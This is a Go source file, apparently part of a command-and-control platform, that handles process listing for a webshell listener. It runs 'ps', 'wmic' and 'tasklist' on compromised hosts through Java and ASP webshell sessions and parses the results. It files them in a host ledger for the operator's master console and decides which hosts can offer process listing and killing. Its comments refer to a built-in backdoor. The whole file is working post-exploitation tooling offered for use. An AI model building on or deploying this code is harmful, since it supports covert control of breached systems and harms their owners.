package bridge

// 0xA2 进程快照。
//
// 平台契约里，0xA2 的进程清单**不走任务结果**：后门把 v2 快照经控制面上报，
// master 的进程页读的是 HostInfoMsg.process_json / process_at（见
// internal/master/api/process.go 的 processCache）。内置后门是「任务结果回一句
// 进程获取成功！，随后单独发快照」。
//
// webshell 没有控制面，所以这里把两件事都做在监听器里：
//  1. 采一份进程表（Linux ps / Windows wmic→tasklist），按 v2 结构落进主机台账；
//  2. hostMsg 把它填进 process_json / process / process_at。
//
// 采集失败时**保留上一次快照**并把原因写进 _process_err（前端读不到就显示空，
// 总比伪造一份「新鲜」的空表强）。

import (
	"context"
	"encoding/json"
	"strconv"
	"strings"
	"time"

	"xuantong/webshelllistener/engines"
)

const (
	procSnapshotVersion = 2
	procMaxEntries      = 2048
)

type procEntry struct {
	Pid     int32  `json:"pid"`
	Ppid    int32  `json:"ppid"`
	Name    string `json:"name"`
	User    string `json:"user"`
	Arch    string `json:"arch"`
	Session int32  `json:"session"`
	Path    string `json:"path"`
}

type procSnapshot struct {
	Version     int         `json:"version"`
	GeneratedAt int64       `json:"generated_at"`
	Total       int         `json:"total"`
	Truncated   bool        `json:"truncated,omitempty"`
	Error       string      `json:"error,omitempty"`
	Entries     []procEntry `json:"entries"`
}

// taskProcList 采集 0xA2：结果文案与内置后门一致（core/process.go）。
func (n *Node) taskProcList(ctx context.Context, ses engines.Session, h *engines.Host) (string, error) {
	snap, err := n.collectProc(ctx, ses, h)
	if err != nil {
		n.store.SetInfo(h.ID, map[string]string{"_process_err": err.Error()})
		return "获取进程失败：" + err.Error(), nil
	}
	b, merr := json.Marshal(snap)
	if merr != nil {
		n.store.SetInfo(h.ID, map[string]string{"_process_err": "快照序列化失败：" + merr.Error()})
		return "获取进程失败：快照序列化失败", nil
	}
	n.store.SetInfo(h.ID, map[string]string{
		"_process_json": string(b),
		"_process_at":   strconv.FormatInt(time.Now().UnixMilli(), 10),
		"_process_err":  "",
	})
	return "进程获取成功！", nil
}

func (n *Node) collectProc(ctx context.Context, ses engines.Session, h *engines.Host) (*procSnapshot, error) {
	var (
		entries []procEntry
		err     error
	)
	if isWindows(h) {
		entries, err = n.collectProcWindows(ctx, ses, h)
	} else {
		entries, err = n.collectProcUnix(ctx, ses, h)
	}
	if err != nil {
		return nil, err
	}
	snap := &procSnapshot{
		Version:     procSnapshotVersion,
		GeneratedAt: time.Now().Unix(),
		Total:       len(entries),
		Entries:     entries,
	}
	if len(entries) > procMaxEntries {
		snap.Entries = entries[:procMaxEntries]
		snap.Total = len(entries)
		snap.Truncated = true
	}
	if snap.Entries == nil {
		snap.Entries = []procEntry{}
	}
	return snap, nil
}

// collectProcUnix：ps -eo 是 procps 的通用写法（列间以空白分隔，comm 可能含空格）。
// Java 马的 Runtime.exec 不认 shell 元字符，所以这里刻意不拼管道与引号。
func (n *Node) collectProcUnix(ctx context.Context, ses engines.Session, h *engines.Host) ([]procEntry, error) {
	out, err := ses.Exec(ctx, "ps -eo pid=,ppid=,user=,comm=")
	if err != nil {
		return nil, err
	}
	entries := parsePS(out)
	if len(entries) == 0 {
		// busybox / 精简环境没有 -eo：退回 ps aux（无 ppid，用户与 PID 仍在）。
		if alt, aerr := ses.Exec(ctx, "ps aux"); aerr == nil {
			entries = parsePSAux(alt)
		}
	}
	if len(entries) == 0 {
		return nil, errNoProcOutput
	}
	return entries, nil
}

// collectProcWindows：wmic 能给 PPID 与可执行路径（Win7 自带），拿不到就退
// tasklist（只有 PID/名称/会话，PPID 记 0）。
func (n *Node) collectProcWindows(ctx context.Context, ses engines.Session, h *engines.Host) ([]procEntry, error) {
	out, err := ses.Exec(ctx, "wmic process get ProcessId,ParentProcessId,Name,ExecutablePath /format:csv")
	if err == nil {
		if entries := parseWMICCSV(out); len(entries) > 0 {
			return entries, nil
		}
	}
	alt, aerr := ses.Exec(ctx, `tasklist /FO CSV /NH`)
	if aerr != nil {
		if err != nil {
			return nil, err
		}
		return nil, aerr
	}
	if entries := parseTasklistCSV(alt); len(entries) > 0 {
		return entries, nil
	}
	return nil, errNoProcOutput
}

var errNoProcOutput = &procErr{"进程列表命令没有返回可解析的输出（可能被目标机策略拒绝）"}

type procErr struct{ msg string }

func (e *procErr) Error() string { return e.msg }

// ---------------------------------------------------------------- 解析

func parsePS(out string) []procEntry {
	var entries []procEntry
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimRight(line, "\r")
		if strings.TrimSpace(line) == "" {
			continue
		}
		f := strings.Fields(line)
		if len(f) < 4 {
			continue
		}
		pid, err := strconv.Atoi(f[0])
		if err != nil || pid <= 0 {
			continue
		}
		ppid, _ := strconv.Atoi(f[1])
		entries = append(entries, procEntry{
			Pid:  int32(pid),
			Ppid: int32(ppid),
			User: f[2],
			Name: strings.Join(f[3:], " "),
		})
	}
	return entries
}

// parsePSAux 解析 `ps aux`：USER PID %CPU %MEM VSZ RSS TTY STAT START TIME COMMAND
func parsePSAux(out string) []procEntry {
	var entries []procEntry
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimRight(line, "\r")
		f := strings.Fields(line)
		if len(f) < 11 {
			continue
		}
		pid, err := strconv.Atoi(f[1])
		if err != nil || pid <= 0 {
			continue
		}
		entries = append(entries, procEntry{
			Pid:  int32(pid),
			User: f[0],
			Name: strings.Join(f[10:], " "),
		})
	}
	return entries
}

// parseWMICCSV：列为 Node,ExecutablePath,Name,ParentProcessId,ProcessId。
// 路径里可能有逗号，所以按「首列节点 + 末两列 PPID/PID + 中间是路径」重组。
func parseWMICCSV(out string) []procEntry {
	var entries []procEntry
	lines := strings.Split(strings.ReplaceAll(out, "\r\n", "\n"), "\n")
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(strings.ToLower(line), "node,") {
			continue
		}
		f := strings.Split(line, ",")
		if len(f) < 5 {
			continue
		}
		pid, err1 := strconv.Atoi(strings.TrimSpace(f[len(f)-1]))
		ppid, err2 := strconv.Atoi(strings.TrimSpace(f[len(f)-2]))
		if err1 != nil || err2 != nil || pid <= 0 {
			continue
		}
		path := strings.Join(f[1:len(f)-3], ",")
		entries = append(entries, procEntry{
			Pid:  int32(pid),
			Ppid: int32(ppid),
			Name: strings.TrimSpace(f[len(f)-3]),
			Path: path,
		})
	}
	return entries
}

// parseTasklistCSV：`"svchost.exe","800","Services","0","12,345 K"`
func parseTasklistCSV(out string) []procEntry {
	var entries []procEntry
	for _, line := range strings.Split(strings.ReplaceAll(out, "\r\n", "\n"), "\n") {
		line = strings.TrimSpace(line)
		if !strings.HasPrefix(line, `"`) {
			continue
		}
		f := strings.Split(line, `","`)
		if len(f) < 3 {
			continue
		}
		name := strings.Trim(f[0], `"`)
		pid, err := strconv.Atoi(strings.Trim(f[1], `"`))
		if err != nil || pid <= 0 {
			continue
		}
		sess, _ := strconv.Atoi(strings.Trim(f[2], `"`))
		entries = append(entries, procEntry{
			Pid:     int32(pid),
			Name:    name,
			Session: int32(sess),
		})
	}
	return entries
}

// ---------------------------------------------------------------- 台账 ⇄ 消息

// processCacheOf 从主机台账取进程快照：legacy 串、v2 原文、上报毫秒。
// process_at 为 0 表示「从未收到快照」——不能拿 now() 冒充（proto 注释写明
// 0 表示未知，master 的进程页靠它判新鲜度）。
func processCacheOf(info map[string]string) (legacy, rawJSON string, at int64) {
	raw := strings.TrimSpace(info["_process_json"])
	if raw == "" {
		return "", "", 0
	}
	at, _ = strconv.ParseInt(strings.TrimSpace(info["_process_at"]), 10, 64)
	var snap procSnapshot
	if err := json.Unmarshal([]byte(raw), &snap); err != nil {
		return "", "", 0
	}
	return legacyString(&snap), raw, at
}

// legacyString 与 master pkg/processlist.LegacyString 同口径：`pid,name ` 循环，
// name 取首个空白 token（旧前端按空白切分，长名会把列切错位）。
func legacyString(snap *procSnapshot) string {
	if snap == nil {
		return ""
	}
	var b strings.Builder
	for _, e := range snap.Entries {
		name := e.Name
		if f := strings.Fields(name); len(f) > 0 {
			name = f[0]
		} else {
			name = "未知"
		}
		b.WriteString(strconv.Itoa(int(e.Pid)))
		b.WriteByte(',')
		b.WriteString(name)
		b.WriteByte(' ')
	}
	return b.String()
}

// processNameOf 从缓存快照里查进程名（0xAA 成功后回「已终止进程 PID x（name）」）。
func processNameOf(info map[string]string, pid int32) string {
	raw := strings.TrimSpace(info["_process_json"])
	if raw == "" {
		return ""
	}
	var snap procSnapshot
	if err := json.Unmarshal([]byte(raw), &snap); err != nil {
		return ""
	}
	for _, e := range snap.Entries {
		if e.Pid == pid {
			return e.Name
		}
	}
	return ""
}

// processCapable 判断该主机是否值得声明进程面能力（proc_list_v2 / proc_kill_v1）。
//
// 经典 ASP（IIS 的 IUSR）连 whoami / tasklist 都会被拒——这是实测结论。给这种
// 主机声明进程能力只会让 master 把「看得见、点不动」的入口暴露给操作员，
// 所以按「ASP 且拿不到运行账户」判定为不支持，其余一律声明。
func processCapable(h *engines.Host) bool {
	if strings.HasPrefix(strings.ToUpper(strings.TrimSpace(h.Cred.Codec)), "ASP_") &&
		strings.TrimSpace(h.Info["CurrentUser"]) == "" {
		return false
	}
	return true
}
